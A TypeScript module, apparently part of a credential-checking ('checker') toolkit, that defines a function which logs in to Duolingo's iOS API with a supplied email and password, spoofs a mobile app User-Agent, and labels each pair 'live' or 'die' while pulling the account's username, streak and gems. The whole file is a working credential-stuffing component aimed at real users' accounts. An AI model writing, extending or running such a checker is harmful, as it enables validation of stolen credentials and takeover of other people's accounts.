import axios from 'axios';
import { randomUserAgent } from '../checkers/utils';

export async function checkDuolingo(email: string, password: string): Promise<{ status: 'live' | 'die' | 'error'; details?: any; message?: string }> {
  try {
    const response = await axios.post('https://ios-api-2.duolingo.com/2023-05-23/login', {
      password: password,
      distinctId: "unique_id_" + Math.random().toString(36).substring(7),
      identifier: email,
      fields: "email,streak,gems,username"
    }, {
      headers: {
        "Host": "ios-api-2.duolingo.com",
        "Accept": "*/*",
        "Content-Type": "application/json",
        "User-Agent": "DuolingoMobile/7.41.0 (iPhone; iOS 18.0; Scale/2.00)",
        "Accept-Language": "en-IQ;q=1.0,ar-IQ;q=0.9,ckb-IQ;q=0.8"
      },
      timeout: 10000,
      validateStatus: () => true // Handle 4xx/5xx manually
    });

    if (response.status === 200) {
      const data = response.data;
      return {
        status: 'live',
        details: {
          username: data.username,
          streak: data.streak,
          gems: data.gems
        },
        message: `Streak: ${data.streak}, Gems: ${data.gems}`
      };
    } else {
      return { status: 'die', message: 'Login failed' };
    }
  } catch (error: any) {
    return { status: 'error', message: error.message };
  }
}
